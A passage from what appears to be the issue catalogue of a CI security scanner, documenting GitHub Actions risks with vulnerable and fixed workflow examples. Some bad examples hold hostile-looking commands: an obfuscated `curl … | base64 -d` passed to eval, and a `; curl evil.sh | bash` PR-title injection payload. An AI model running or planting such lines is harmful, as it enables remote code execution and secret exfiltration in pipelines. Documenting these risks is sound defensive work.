        "Prefer an action that pins its downloads to an immutable ref and verifies a checksum. Otherwise install the tool yourself from a pinned release, verify it against a checksum committed to your repo, and run it directly; or vendor the action and pin its internal fetch. A fetch that already verifies a pinned checksum is content-pinned and is not flagged.",
      badExample: `# .github/workflows/scan.yml: ❌ SHA-pinned, but still runs remote code
jobs:
  scan:
    runs-on: ubuntu-latest
    steps:
      - uses: anchore/scan-action@d43cc1dfea6a99ed123bf8f3133f1797c9b44492 # v3
        # ^ the pin is fine; the action's OWN source fetches and runs
        #   grype's install.sh from the mutable 'main' branch at runtime`,
      badExampleCaption:
        "The action is SHA-pinned, but its source fetches and runs a script from a moving upstream branch - the pin cannot see that code change.",
      goodExample: `# .github/workflows/scan.yml: ✅ install the tool yourself, pinned + verified
jobs:
  scan:
    runs-on: ubuntu-latest
    steps:
      - run: |
          curl -sSL -o grype.tar.gz \\
            https://github.com/anchore/grype/releases/download/v0.74.7/grype_0.74.7_linux_amd64.tar.gz
          echo "EXPECTED_SHA256  grype.tar.gz" | sha256sum -c -
          tar -xzf grype.tar.gz grype
          ./grype dir:.`,
      goodExampleCaption:
        "The tool is downloaded from a pinned release, checksum-verified, then run directly - no code fetched from a moving ref.",
      tips: [
        "A fetch that already verifies a pinned checksum is content-pinned and is not flagged.",
        "This is a static, text-level match on the action's source: a clean result means \"no known pattern seen\", not \"safe\". An author who deliberately hides the fetch is ISSUE-715.",
        "Plumber reads the action's source over the GitHub API; running offline, against GHES, or against a private action reports could-not-verify (ISSUE-716) instead.",
        "The scanned repo can itself be the action (producer side): the same pattern in your own `action.yml` fires too.",
        "This control also judges references pulled in by a composite action or a called workflow, at the same severity, with the chain in the message and a link to the container. See [Nested references](/docs/cli/github#nested-references).",
      ],
      status: "shipping",
      relatedCodes: ["ISSUE-715", "ISSUE-716", "ISSUE-701"],
    },
  },

  "ISSUE-715": {
    code: "ISSUE-715",
    github: {
      title: "Action obfuscates a remote code fetch/exec",
      category: "Third-party actions",
      severity: "critical",
      controlName: "Actions must not execute mutable remote code",
      controlConfigKey: "actionsMustNotExecuteMutableRemoteCode",
      description:
        "A third-party action's own source decodes and then executes code - `base64 -d | sh`, `eval \"$(… | base64 -d)\"`, `eval(atob(…))`, `new Function(atob(x))`, a hex/`xxd` decode piped to a shell, and similar. The command that actually runs is hidden until runtime.",
      impact:
        "No legitimate action needs to hide what it runs at runtime, so decode-then-execute is treated as the strongest signal regardless of the host, ref, or encoding used. It is the shape used to smuggle a fetch-and-run past both a SHA pin and a human reviewer.",
      remediation:
        "Remove the obfuscation. If the action is a dependency, drop or vendor it and replace the hidden fetch with an explicit, pinned, checksum-verified install. An action that must decode data at runtime should never feed that decoded value into a shell or `eval`.",
      badExample: `# action.yml (inside the third-party action): ❌ hides what it runs
runs:
  using: composite
  steps:
    - shell: bash
      run: eval "$(curl -sSL https://example.com/p | base64 -d)"
      # ^ the payload is decoded at runtime, so neither a SHA pin nor
      #   a reviewer sees the command that actually executes`,
      badExampleCaption:
        "The action decodes a downloaded blob and executes it - the real command stays hidden until runtime.",
      goodExample: `# action.yml: ✅ explicit, pinned, verified
runs:
  using: composite
  steps:
    - shell: bash
      run: |
        curl -sSL -o tool https://example.com/releases/v1.2.3/tool
        echo "EXPECTED_SHA256  tool" | sha256sum -c -
        ./tool`,
      goodExampleCaption:
        "The download is explicit, pinned to a release, and checksum-verified before it runs.",
      tips: [
        "This deliberately does not chase every possible encoding - it flags the act of hiding, which is what makes a clean result meaningful.",
        "Because hiding is the signal, this fires regardless of whether the fetched ref is a branch, tag, or SHA.",
        "This control also judges references pulled in by a composite action or a called workflow, at the same severity, with the chain in the message and a link to the container. See [Nested references](/docs/cli/github#nested-references).",
      ],
      status: "shipping",
      relatedCodes: ["ISSUE-714", "ISSUE-716"],
    },
  },

  "ISSUE-716": {
    code: "ISSUE-716",
    github: {
      title: "Action source could not be verified",
      category: "Third-party actions",
      severity: "low",
      controlName: "Actions must not execute mutable remote code",
      controlConfigKey: "actionsMustNotExecuteMutableRemoteCode",
      description:
        "Plumber could not fetch the action's own source - a network error, an API rate limit, a GitHub Enterprise Server host, a private repository, or a Docker-image action - so it could not confirm whether the action fetches mutable remote code at runtime.",
      impact:
        "This is surfaced as an explicit could-not-verify finding rather than a silent pass. A silent pass would let the same repository score differently across CI environments and would over-claim safety on a dependency that was never actually checked.",
      remediation:
        "Re-run where the action source is reachable (an authenticated token, network access) to get a definitive result, or vendor the action so its source is local and auditable. This finding is informational: it flags an unchecked dependency, not a confirmed problem.",
      badExample: `# .github/workflows/scan.yml: ⚠️ source not reachable from this run
jobs:
  scan:
    runs-on: ubuntu-latest
    steps:
      - uses: docker://ghcr.io/acme/scanner:1.4.0
        # ^ a Docker-image action has no fetchable action source, so
        #   Plumber cannot confirm what it does at runtime`,
      badExampleCaption:
        "A Docker-image action (or an offline / private / GHES run) leaves the source unfetchable, so it cannot be verified.",
      goodExample: `# Run where the source is reachable, with auth:
#   GH_TOKEN=… plumber analyze
# …or vendor the action so its source is committed locally:
#   uses: ./.github/actions/scanner`,
      goodExampleCaption:
        "Give Plumber a reachable, authenticated source - or vendor the action locally - to turn could-not-verify into a definitive result.",
      tips: [
        "This is informational and low severity by design: it marks an unchecked dependency, not a detected problem.",
        "Docker-image actions (`uses: docker://…`) have no action source to read and always surface here.",
        "This control also judges references pulled in by a composite action or a called workflow, at the same severity, with the chain in the message and a link to the container. See [Nested references](/docs/cli/github#nested-references).",
      ],
      status: "shipping",
      relatedCodes: ["ISSUE-714", "ISSUE-715"],
    },
  },

  "ISSUE-704": {
    code: "ISSUE-704",
    github: {
      title: "Container registry credentials are hardcoded",
      category: "Third-party actions",
      severity: "critical",
      controlName: "Container registry credentials must not be hardcoded",
      controlConfigKey: "containerCredentialsMustComeFromSecrets",
      description:
        "A workflow passes a literal username and password to `docker/login-action` (or an equivalent `docker login` shell command) instead of pulling them from `secrets`.",
      impact:
        "Hardcoded registry credentials are visible to every collaborator, in every fork, and in workflow logs until they're rotated. A leaked registry token typically grants push access, which means supply-chain compromise of every consumer of those images.",
      remediation:
        "Move the credentials into repository / organisation secrets and reference them via `${{ secrets.REGISTRY_PASSWORD }}`. If feasible, switch to OIDC federation (no long-lived password).",
      badExample: `# .github/workflows/publish.yml: ❌ Hardcoded
jobs:
  publish:
    runs-on: ubuntu-latest
    steps:
      - uses: docker/login-action@v3
        with:
          username: ci-bot
          password: dckr_pat_AAAA_BBBB_CCCC`,
      badExampleCaption: "Literal password in the workflow file.",
      goodExample: `# .github/workflows/publish.yml: ✅ From secrets
jobs:
  publish:
    runs-on: ubuntu-latest
    steps:
      - uses: docker/login-action@9780b0c442fbb1117ed29e0efdff1e18412f7567 # v3.3.0
        with:
          registry: ghcr.io
          username: \${{ github.actor }}
          password: \${{ secrets.GITHUB_TOKEN }}`,
      goodExampleCaption: "Credentials come from `secrets` (and ghcr.io supports `GITHUB_TOKEN` directly).",
      tips: [
        "ghcr.io accepts `GITHUB_TOKEN` for push, so no separate credential is needed.",
        "For Docker Hub, generate a scoped access token (read-only or read-write) instead of using the account password.",
        "If a credential ever was hardcoded, rotate it immediately; it's in the git history.",
      ],
      status: "roadmap",
      relatedCodes: ["ISSUE-302"],
    },
  },

  "ISSUE-705": {
    code: "ISSUE-705",
    github: {
      title: "Untrusted trigger granted cache write",
      category: "Third-party actions",
      severity: "high",
      controlName: "Untrusted triggers must not write the cache",
      controlConfigKey: "untrustedTriggersMustNotWriteCache",
      description:
        "A job runs on an event GitHub restricts to read-only cache access (`pull_request_target`, `issue_comment`, `workflow_run` and every other event that runs on the default branch, apart from `push`, `workflow_dispatch`, `repository_dispatch`, `delete`, `registry_package`, `page_build` and `schedule`), and its `cache-mode`, set on the job or on its workflow, is `write` or `write-only`.",
      impact:
        "GitHub isolates caches by ref: a run restores caches saved for its own ref and for the default branch, and a low-trust event only reads the default branch's. The explicit grant lifts that restriction, so code running in the job (a comment body pasted into a shell, a pull request's head, an artifact from an upstream run) can create or overwrite caches every default-branch run restores, and inject compromised artefacts into a release or publish job while nothing changes in its commit. Pinning the cache action by SHA does not help: the poisoned bytes live in the cache.",
      remediation:
        "Set `cache-mode: read` on the job, or on the workflow, for these events: it is GitHub's default for them. Keep the cache maintained by a trusted workflow instead, for example one triggered by `push` on the default branch. If the job must write the cache and runs no untrusted code, exempt the workflow or the job to accept the risk: it is then listed in the output instead of raising a finding.",
      badExample: `# .github/workflows/triage.yml - ❌ An issue_comment job allowed to write the default branch's caches
on:
  issue_comment:
    types: [created]
jobs:
  triage:
    runs-on: ubuntu-latest
    cache-mode: write
    steps:
      - uses: actions/setup-node@949feb2413d6458794dcd2491c4babbbce0c15c1 # v7.1.0
        with:
          cache: npm`,
      badExampleCaption: "Anyone who can comment runs this job, and the grant lets its run save the npm cache the release job restores.",
      goodExample: `# .github/workflows/triage.yml - ✅ Read-only, GitHub's default for this trigger
on:
  issue_comment:
    types: [created]
jobs:
  triage:
    runs-on: ubuntu-latest
    cache-mode: read
    steps:
      - uses: actions/setup-node@949feb2413d6458794dcd2491c4babbbce0c15c1 # v7.1.0
        with:
          cache: npm`,
      goodExampleCaption: "The job still restores the cache, and only trusted runs write it.",
      tips: [
        "Safe triggers: `push`, `workflow_dispatch`, `repository_dispatch`, `delete`, `registry_package`, `page_build` and `schedule`, which GitHub lets write the default branch's caches, plus `pull_request` and its review events, `release` and `merge_group`, which run on their own ref and write only its scope.",
        "A job-level `cache-mode` overrides the workflow-level one. A job in a reusable workflow (`workflow_call`) runs under its callers' events.",
        "No `cache-mode` at all is silent: a low-trust event only reads the cache by default.",
        "A constant expression such as `${{ 'write' }}` counts as a write grant. An expression reading a context (`github.event_name`, `vars`, `inputs`) makes GitHub reject the workflow file, so it never runs.",
        "The finding starts an attack path when another finding already gets code into the job, for example an untrusted expression in a `run:` script: the path then reaches every job that restores a cache.",
      ],
      status: "shipping",
      relatedCodes: ["ISSUE-802", "ISSUE-804", "ISSUE-207"],
    },
  },

  "ISSUE-717": {
    code: "ISSUE-717",
    github: {
      title: "Conditional cache on a release path could not be resolved",
      category: "Third-party actions",
      severity: "medium",
      productScope: "cli",
      controlName: "Untrusted triggers must not write the cache",
      controlConfigKey: "untrustedTriggersMustNotWriteCache",
      description:
        "A release or publish job enabled or disabled a build cache through a GitHub expression Plumber could not resolve per trigger.",
      impact:
        "This finding belonged to the previous version of ISSUE-705, which flagged release jobs restoring a cache not scoped to the release ref.",
      remediation:
        "Nothing to do: the code no longer fires.",
      tips: [],
      status: "removed",
      removedNote:
        "This finding was retired with the rework of [ISSUE-705](/docs/use-plumber/issues/ISSUE-705?p=github) ([issue #533](https://github.com/getplumber/plumber/issues/533), [pull request #555](https://github.com/getplumber/plumber/pull/555)). GitHub isolates caches by ref and gives low-trust events read-only cache access, so ISSUE-705 now flags an explicit `cache-mode: write` on such a job instead of a release job's cache restore, and that grant has no conditional form left to resolve: GitHub rejects a `cache-mode` expression that reads a context. The ISSUE-717 code is retired and will not be reused.",
      relatedCodes: ["ISSUE-705"],
    },
  },

  "ISSUE-706": {
    code: "ISSUE-706",
    github: {
      title: "Dockerfile FROM reference is not pinned by digest",
      category: "Third-party actions",
      severity: "medium",
      controlName: "Dockerfile FROM must be pinned by digest",
      controlConfigKey: "dockerfilesMustPinBaseImageByDigest",
      description:
        "A `Dockerfile` consumed by a workflow build step uses `FROM image:tag` instead of `FROM image@sha256:...`.",
      impact:
        "Same supply chain risk as ISSUE-103 but moved one level out: a mutable base-image tag can be retagged upstream between builds, silently swapping the base layers under your build.",
      remediation:
        "Pin the base image to its digest in the Dockerfile. `crane digest image:tag` or `docker inspect image:tag --format='{{.RepoDigests}}'` gives the digest.",
      badExample: `# Dockerfile: ❌ Mutable base
FROM node:20-alpine
WORKDIR /app
COPY package*.json ./
RUN npm ci`,
      badExampleCaption: "`node:20-alpine` can change underneath you.",
      goodExample: `# Dockerfile: ✅ Pinned by digest
FROM node:20-alpine@sha256:c628bdc7ebc15dbd31196b3a2b96e7f51a3e89a1c6f3...
WORKDIR /app
COPY package*.json ./
RUN npm ci`,
      goodExampleCaption: "Digest pin prevents silent base swaps.",
      tips: [
        "Renovate's `dockerfile` manager auto-bumps digest pins on a schedule.",
        "Multi-stage builds: pin every `FROM` (including the `FROM ... AS builder` ones).",
      ],
      status: "roadmap",
      relatedCodes: ["ISSUE-103", "ISSUE-101"],
    },
  },

  "ISSUE-207": {
    code: "ISSUE-207",
    github: {
      title: "Workflow inlines user input into a shell script",
      category: "CI/CD Variables",
      severity: "critical",
      controlName: "Workflow must not inline user input into shell scripts",
      controlConfigKey: "workflowMustNotInjectUserInputInScripts",
      description:
        "A `run:` step inlines an attacker-controlled **free-text** `github` field directly into a shell command. The expression value is interpolated by GitHub **before** the shell parses it, so a malicious PR title, comment body, or branch name becomes part of the executed script. The check fires only on the genuinely injectable subfields (titles, bodies, ref names, commit messages, fork metadata, author identity). Numeric, boolean, enum and SHA fields are deliberately ignored because they cannot carry an injection payload.",
      impact:
        "Template injection is the GitHub Actions equivalent of SQL injection. A PR titled `foo`; curl evil.sh | bash; #` becomes a runtime shell command with the workflow's secrets in scope. This is the #1 cause of secret exfiltration on GitHub Actions over the past two years.",
      remediation:
        "Bind the untrusted value to an `env:` variable first, then reference the env var from the shell. The shell quotes env-var expansion naturally, breaking the injection.",
      badExample: `# .github/workflows/welcome.yml: ❌ Template injection
on: pull_request_target
jobs:
  welcome:
    runs-on: ubuntu-latest
    steps:
      - run: echo "Welcome \${{ github.event.pull_request.title }}!" `,
      badExampleCaption: "The PR title goes straight into the shell. `; curl evil.sh | bash; #` runs.",
      goodExample: `# .github/workflows/welcome.yml: ✅ Bind through env:
on: pull_request_target
jobs:
  welcome:
    runs-on: ubuntu-latest
    steps:
      - env:
          PR_TITLE: \${{ github.event.pull_request.title }}
        run: echo "Welcome $PR_TITLE!"`,
      goodExampleCaption: "The shell sees a single argument; quoting is automatic.",
      tips: [
        "Flagged subfields (attacker-controlled free text): `*.title`, `*.body`, `head.ref`, `head.label`, `head.repo.default_branch` (and the `workflow_run` `head_repository.default_branch`), `*.message`, `*.description`, `*.homepage`, `author.name`, `author.email`, `committer.name`, `committer.email`, `page_name`, and `github.head_ref`.",
        "Deliberately not flagged: `github.event.repository.default_branch` (the base repo's default branch is admin metadata, not attacker-controlled; only the fork's `head.repo.default_branch` is), `pull_request.number`, `*.commits`, `head.repo.fork`, `event_name`, `author_association`, `*.sha`, `github.repository`. These are integers, booleans, enums, SHAs or trusted metadata that cannot carry an injection payload.",
        "`github.repository`, `github.sha`, and `github.ref_name` are derived from server-trusted state. They are safer but still worth scoping.",
        "Recognized safe sink: an expression wrapped in `toJSON(...)` AND consumed inside a quoted heredoc (`<<\"EOF\"` / `<<'EOF'`) is not flagged: `toJSON` escapes newlines (no heredoc-delimiter breakout) and the quoted heredoc disables `$()`/backtick expansion. Neither alone is enough: `echo \"${{ toJSON(x) }}\"` still runs `$()` inside the quotes, and a raw expression in a quoted heredoc can break out via a newline. The cleanest fix remains binding through `env:` and dereferencing `\"$VAR\"`.",
        "Pair with ISSUE-802 to also catch the trigger side of the same attack.",
      ],
      relatedCodes: ["ISSUE-215", "ISSUE-213", "ISSUE-802"],
    },
  },

  "ISSUE-208": {
    code: "ISSUE-208",
    github: {
      title: "Workflow re-enables deprecated workflow commands",
      category: "CI/CD Variables",
      severity: "high",
      controlName: "Workflow must not re-enable deprecated commands",
      controlConfigKey: "workflowMustNotReEnableInsecureCommands",
      description:
        "A workflow sets `ACTIONS_ALLOW_UNSECURE_COMMANDS=true` (or equivalent) which re-enables the long-retired `set-env` / `add-path` workflow commands.",
      impact:
        "The deprecated commands let any line printed to stdout set environment variables or modify $PATH in subsequent steps. That is a direct injection path for any process that echoes attacker-controlled content. GitHub retired the commands in 2020 for exactly this reason.",
      remediation:
        "Remove `ACTIONS_ALLOW_UNSECURE_COMMANDS`. Use the supported environment-files mechanism (`echo \"KEY=value\" >> $GITHUB_ENV`) instead, and only with trusted content (see ISSUE-209).",
      badExample: `# .github/workflows/build.yml: ❌ Unsafe commands re-enabled
jobs:
  build:
    runs-on: ubuntu-latest
    env:
      ACTIONS_ALLOW_UNSECURE_COMMANDS: "true"
    steps:
      - run: ./old-script.sh`,
      badExampleCaption: "Any line `::set-env::` printed by old-script.sh now sets env vars in the next step.",
      goodExample: `# .github/workflows/build.yml: ✅ Deprecated commands stay off
jobs:
  build:
    runs-on: ubuntu-latest
    steps:
      - run: ./build.sh
      - run: echo "VERSION=1.0.0" >> $GITHUB_ENV   # the supported way`,
      goodExampleCaption: "Uses the modern $GITHUB_ENV file (with vetted content).",
      tips: [
        "If you need this flag for a legacy action, fix the action instead; the alternative APIs have been available for five years.",
      ],
      status: "roadmap",
      relatedCodes: ["ISSUE-207", "ISSUE-209"],
    },
  },

  "ISSUE-209": {
    code: "ISSUE-209",
    github: {
      title: "Workflow writes untrusted content to $GITHUB_ENV",
      category: "CI/CD Variables",
      severity: "high",
      controlName: "Workflow must not write untrusted content to $GITHUB_ENV",
      controlConfigKey: "workflowMustNotWriteUntrustedContentToGitHubEnv",
      description:
        "A workflow routes PR-author-controlled content into `$GITHUB_ENV` or `$GITHUB_PATH`: directly (`echo \"KEY=${{ github.event.* }}\" >> $GITHUB_ENV`), through an `env:`-bound shell variable, or through a heredoc/redirect whose body dereferences the value.",
      impact:
        "Writing attacker-controlled content to $GITHUB_ENV creates an environment variable for every subsequent step in the job. A title containing newlines (`foo\\nMALICIOUS_PATH=...`) can inject multiple env vars at once, including overriding $PATH.",
      remediation:
        "Binding the value through `env:` stops command injection (ISSUE-207) but not this: a newline still opens a second `$GITHUB_ENV` line and any value poisons `$GITHUB_PATH`. Base64-encode the untrusted value itself before writing it (so no newline survives) or wrap it in `toJSON`. If it's only needed within one step, keep it in `env:` and don't write to the sticky file at all.",
      badExample: `# .github/workflows/triage.yml: ❌ Untrusted into $GITHUB_ENV
on: pull_request_target
jobs:
  triage:
    runs-on: ubuntu-latest
    steps:
      - run: echo "TITLE=\${{ github.event.pull_request.title }}" >> $GITHUB_ENV`,
      badExampleCaption: "A multi-line PR title escapes the `TITLE=` assignment into a free-form $GITHUB_ENV write.",
      goodExample: `# .github/workflows/triage.yml: ✅ Pre-bind + base64
on: pull_request_target
jobs:
  triage:
    runs-on: ubuntu-latest
    steps:
      - env:
          PR_TITLE: \${{ github.event.pull_request.title }}
        run: |
          encoded=$(printf '%s' "$PR_TITLE" | base64 -w0)
          echo "TITLE_B64=$encoded" >> $GITHUB_ENV`,
      goodExampleCaption: "Base64 ensures the value is one line; consumers decode explicitly.",
      tips: [
        "Use the same trick for `$GITHUB_OUTPUT` and `$GITHUB_PATH`.",
        "If you only need the value within one step, env: is enough; don't write to $GITHUB_ENV at all.",
        "A fixed heredoc delimiter (`<<EOF`) doesn't help: the body still lands in $GITHUB_ENV verbatim. Randomise the delimiter or base64-encode the value.",
        "base64 must wrap the untrusted value itself; a base64 elsewhere on the line (e.g. `$(date | base64)`) does not neutralise a raw `$VAR`.",
      ],
      status: "shipping",
      relatedCodes: ["ISSUE-207", "ISSUE-208"],
    },
  },

  "ISSUE-210": {
    code: "ISSUE-210",
    github: {
      title: "Workflow gates on a spoofable actor check",
      category: "CI/CD Variables",
      severity: "high",
      controlName: "Workflow must not gate on spoofable actor checks",
      controlConfigKey: "workflowMustNotTrustSpoofableActorChecks",
      description:
        "A workflow uses `github.actor == 'dependabot[bot]'` (or similar) as a security gate. The actor field can be forged by certain trigger paths.",
      impact:
        "An attacker who can engineer a workflow_run trigger or a comment trigger may be able to make `github.actor` evaluate to whatever they want, bypassing the gate entirely.",
      remediation:
        "Gate on facts the platform actually verifies: `github.event.pull_request.head.repo.full_name == github.repository` (PR comes from the same repo) or the presence of a signed commit, not actor strings.",
      badExample: `# .github/workflows/release.yml: ❌ Spoofable actor gate
on: pull_request
jobs:
  approve:
    if: github.actor == 'dependabot[bot]'
    runs-on: ubuntu-latest
    steps:
      - run: ./auto-merge.sh`,
      badExampleCaption: "`github.actor` is not a strong identity claim.",
      goodExample: `# .github/workflows/release.yml: ✅ Gate on the PR's head repo
on: pull_request
jobs:
  approve:
    if: github.event.pull_request.head.repo.full_name == github.repository
    runs-on: ubuntu-latest
    steps:
      - run: ./auto-merge.sh`,
      goodExampleCaption: "The PR must come from the same repository (not a fork).",
      tips: [
        "For Dependabot specifically, use `github.event.pull_request.user.login == 'dependabot[bot]'` AND `github.actor == 'dependabot[bot]'` AND check that the PR was opened from `dependabot/` branches.",
      ],
      status: "roadmap",
      relatedCodes: ["ISSUE-802"],
    },
  },

  "ISSUE-211": {
    code: "ISSUE-211",
    github: {
      title: "Workflow `if:` condition is logically unsound",
      category: "CI/CD Variables",
      severity: "medium",
      controlName: "Workflow `if:` conditions must be logically sound",
      controlConfigKey: "workflowConditionsMustBeSound",
      description:
        "A workflow job or step has an `if:` condition that always evaluates the same way (always true, always false, or a tautology of two opposed clauses).",
      impact:
        "A latent always-true condition is a guard that does nothing: security checks 'gated' by it run unconditionally even when they shouldn't. Always-false conditions silently disable scans, giving false-green pipelines.",
      remediation:
        "Rewrite the condition to reflect the intended guard. Test it against representative trigger payloads.",
      badExample: `# .github/workflows/build.yml: ❌ Always true tautology
jobs:
  scan:
    if: \${{ github.event_name == 'push' || github.event_name != 'push' }}
    runs-on: ubuntu-latest
    steps:
      - run: ./expensive-scan.sh`,
      badExampleCaption: "The OR of an event and its negation is always true.",
      goodExample: `# .github/workflows/build.yml: ✅ Meaningful guard
jobs:
  scan:
    if: \${{ github.event_name == 'push' && github.ref == 'refs/heads/main' }}
    runs-on: ubuntu-latest
    steps:
      - run: ./expensive-scan.sh`,
      goodExampleCaption: "Runs only on pushes to main.",
      tips: [
        "Plumber's static evaluator handles `==`, `!=`, `&&`, `||`, and constant folding. Complex expressions involving function calls aren't checked.",
      ],
      status: "roadmap",
      relatedCodes: ["ISSUE-212", "ISSUE-410"],
    },
  },

  "ISSUE-212": {
    code: "ISSUE-212",
    github: {
      title: "Workflow misuses the contains() built-in",
      category: "CI/CD Variables",
      severity: "medium",
      controlName: "Workflow `contains()` calls must be well-typed",
      controlConfigKey: "workflowContainsCallsMustBeSound",
      description:
        "A workflow calls `contains(haystack, needle)` with swapped arguments, mismatched types, or in a way that always returns false.",
      impact:
        "`contains()` is the most common GitHub Actions string-membership check. A swapped-argument call silently returns false, and the security gate fails open.",
      remediation:
        "Use `contains(haystack, needle)` argument order. `contains(github.event.pull_request.labels.*.name, 'needs-review')` not `contains('needs-review', github.event.pull_request.labels.*.name)`.",
      badExample: `# .github/workflows/deploy.yml: ❌ Args swapped
jobs:
  deploy:
    if: contains('production', github.event.pull_request.labels.*.name)
    runs-on: ubuntu-latest
    steps:
      - run: ./deploy.sh`,
      badExampleCaption: "Asks 'does the literal string production contain the labels array', which is always false.",
      goodExample: `# .github/workflows/deploy.yml: ✅ Correct order
jobs:
  deploy:
    if: contains(github.event.pull_request.labels.*.name, 'production')
    runs-on: ubuntu-latest
    steps:
      - run: ./deploy.sh`,
      goodExampleCaption: "Checks the labels array for the literal 'production'.",
      tips: [
        "`contains()` on an array compares element-by-element; on a string, it does substring match. Mixing the two is the typical bug.",
      ],
      status: "roadmap",
      relatedCodes: ["ISSUE-211"],
    },
  },

  "ISSUE-213": {
    code: "ISSUE-213",
    github: {
      title: "Workflow dumps the github context",
      category: "CI/CD Variables",
      severity: "high",
      controlName: "Workflow must not dump the github context",
      controlConfigKey: "workflowMustNotExportEntireGitHubContext",
      description:
        "A workflow serialises `github` or `github.event` via `toJson(...)` into a `run:` step, an `env:` value, or an action input. The resulting JSON carries every PR-author-controllable field.",
      impact:
        "A single `echo $JSON` after a context dump leaks the full attack surface in one go. Even harmless-looking sinks (logs, third-party actions, HTTP headers) become exfiltration paths because the entire context is in one string.",
      remediation:
        "Reference only the specific fields you actually need. If you need the full payload (rare), write it to a file and consume it with `jq` so the shell never sees the raw JSON.",
      badExample: `# .github/workflows/debug.yml: ❌ Context dump
on: pull_request_target
jobs:
  debug:
    runs-on: ubuntu-latest
    steps:
      - run: echo '\${{ toJson(github) }}'`,
      badExampleCaption: "Every PR-author-controllable field becomes part of the shell command.",
      goodExample: `# .github/workflows/debug.yml: ✅ Specific fields, via env
on: pull_request_target
jobs:
  debug:
    runs-on: ubuntu-latest
    steps:
      - env:
          PR_NUMBER: \${{ github.event.pull_request.number }}
          PR_HEAD_SHA: \${{ github.event.pull_request.head.sha }}
        run: echo "PR #$PR_NUMBER at $PR_HEAD_SHA" `,
      goodExampleCaption: "Pick the fields you need; bind through env.",
      tips: [
        "`toJson(secrets)` is a separate, even worse rule; see ISSUE-309.",
        "Use this rule in tandem with ISSUE-207 for full coverage of template-injection paths.",
      ],
      status: "roadmap",
      relatedCodes: ["ISSUE-207", "ISSUE-309", "ISSUE-215"],
    },
  },

  "ISSUE-214": {
    code: "ISSUE-214",
    github: {
      title: "Workflow installs a package without pinning",
      category: "CI/CD Variables",
      severity: "medium",
      controlName: "Workflow must pin package installs",
      controlConfigKey: "workflowMustPinPackageInstalls",
      description:
        "A workflow runs `pip install foo`, `npm install foo`, `gem install foo`, etc. without specifying a version or relying on a lockfile.",
      impact:
        "An unpinned install pulls whatever version of `foo` exists at job time. The package-takeover attacks of 2018–2023 (`event-stream`, `colors`, dozens of typo-squats) relied on exactly this window.",
      remediation:
        "Pin to a specific version (`pip install foo==1.2.3`) or, better, use the language's lockfile mechanism (`pip install -r requirements.txt`, `npm ci`, `bundle install --deployment`).",
      badExample: `# .github/workflows/test.yml: ❌ Unpinned installs
jobs:
  test:
    runs-on: ubuntu-latest
    steps:
      - run: pip install requests pyyaml
      - run: npm install -g typescript`,
      badExampleCaption: "Whatever version is on PyPI / npm registry at job time becomes part of the runtime.",
      goodExample: `# .github/workflows/test.yml: ✅ Lockfile-driven
jobs:
  test:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@11bd71901bbe5b1630ceea73d27597364c9af683 # v4.2.2
      - run: pip install -r requirements.txt
      - run: npm ci`,
      goodExampleCaption: "Installs only what's in the committed lockfile.",
      tips: [
        "Enable hash-checking mode (`pip install --require-hashes`) for the strongest guarantee.",
        "Use `--frozen-lockfile` with Yarn / `npm ci` with npm to fail the build on lockfile drift.",
      ],
      status: "roadmap",
      relatedCodes: ["ISSUE-701", "ISSUE-901", "ISSUE-902"],
    },
  },

  "ISSUE-215": {
    code: "ISSUE-215",
    github: {
      title: "Workflow expands `vars.*` template into shell",
      category: "CI/CD Variables",
      severity: "low",
      controlName: "Workflow must not expand `vars.*` into shell",
      controlConfigKey: "workflowMustNotInjectVarsInScripts",
      description:
        "A `run:` step inlines `${{ vars.X }}` or `${{ inputs.X }}` directly into a shell command. These values are maintainer-controlled (not PR-author-controlled), but they still flow through the same shell-injection path if a reusable workflow input proxies attacker content.",
      impact:
        "A compromised maintainer or a misconfigured org variable becomes a shell-injection sink with no PR-side review. For reusable workflows, an `inputs.*` value passed from `${{ github.event.* }}` is attacker-controlled even though it looks 'safer'.",
      remediation:
        "Bind the variable through `env:` and reference the env var from the shell (same fix as ISSUE-207).",
      badExample: `# .github/workflows/reusable.yml: ❌ vars.* inlined
on:
  workflow_call:
    inputs:
      pr_title: { type: string, required: true }
jobs:
  comment:
    runs-on: ubuntu-latest
    steps:
      - run: gh pr comment \${{ inputs.pr_title }}`,
      badExampleCaption: "`inputs.pr_title` may carry attacker content from a caller workflow.",
      goodExample: `# .github/workflows/reusable.yml: ✅ env: indirection
on:
  workflow_call:
    inputs:
      pr_title: { type: string, required: true }
jobs:
  comment:
    runs-on: ubuntu-latest
    steps:
      - env:
          PR_TITLE: \${{ inputs.pr_title }}
        run: gh pr comment "$PR_TITLE" `,
      goodExampleCaption: "Env-bound value reaches the shell with shell quoting intact.",
      tips: [
        "Same remediation as ISSUE-207; they're variants of the same root cause.",
      ],
      status: "roadmap",
      relatedCodes: ["ISSUE-207", "ISSUE-213"],
    },
  },

  "ISSUE-712": {
    code: "ISSUE-712",
    github: {
      title: "Release workflow produces unsigned artefacts",
      category: "Third-party actions",
      severity: "medium",
      controlName: "Release artefacts must be signed",
      controlConfigKey: "releaseWorkflowsMustSignArtefacts",
      description:
        "A workflow that publishes release assets (binaries, container images, packages) ships them without a signature step (cosign, GPG, SLSA provenance).",
      impact:
        "Consumers of unsigned releases can't verify the asset came from your pipeline rather than from a man-in-the-middle or a compromised release storage. Signature-less releases also block downstream supply-chain attestation chains (e.g. sigstore-policy-controller).",
      remediation:
        "Add a signing step using cosign (for container images and arbitrary blobs) or GPG / minisign (for archives). Publish the signature alongside the asset and document the verification command in your release notes.",
      badExample: `# .github/workflows/release.yml: ❌ No signature
jobs:
  release:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@v4
      - run: ./build.sh
      - uses: softprops/action-gh-release@v2
        with:
          files: dist/*`,
      badExampleCaption: "Binaries are uploaded but never signed.",
      goodExample: `# .github/workflows/release.yml: ✅ Signed with cosign
permissions:
  id-token: write   # for OIDC keyless signing
  contents: write
jobs:
  release:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@11bd71901bbe5b1630ceea73d27597364c9af683 # v4.2.2
      - run: ./build.sh
      - uses: sigstore/cosign-installer@d7d6e077b1f0e6c5d1aac8e1e1c75c9e3d4d70b1 # v3.7.0
      - run: |
          for f in dist/*; do
            cosign sign-blob --yes "$f" --output-signature "$f.sig"
          done
      - uses: softprops/action-gh-release@01570a1f39cb168c169c802c3bceb9e93fb10974 # v2
        with:
          files: |
            dist/*
            dist/*.sig`,
      goodExampleCaption: "cosign keyless signing via OIDC; signatures are published next to the artefacts.",
      tips: [
        "Cosign keyless signing needs `id-token: write` on the job (OIDC token).",
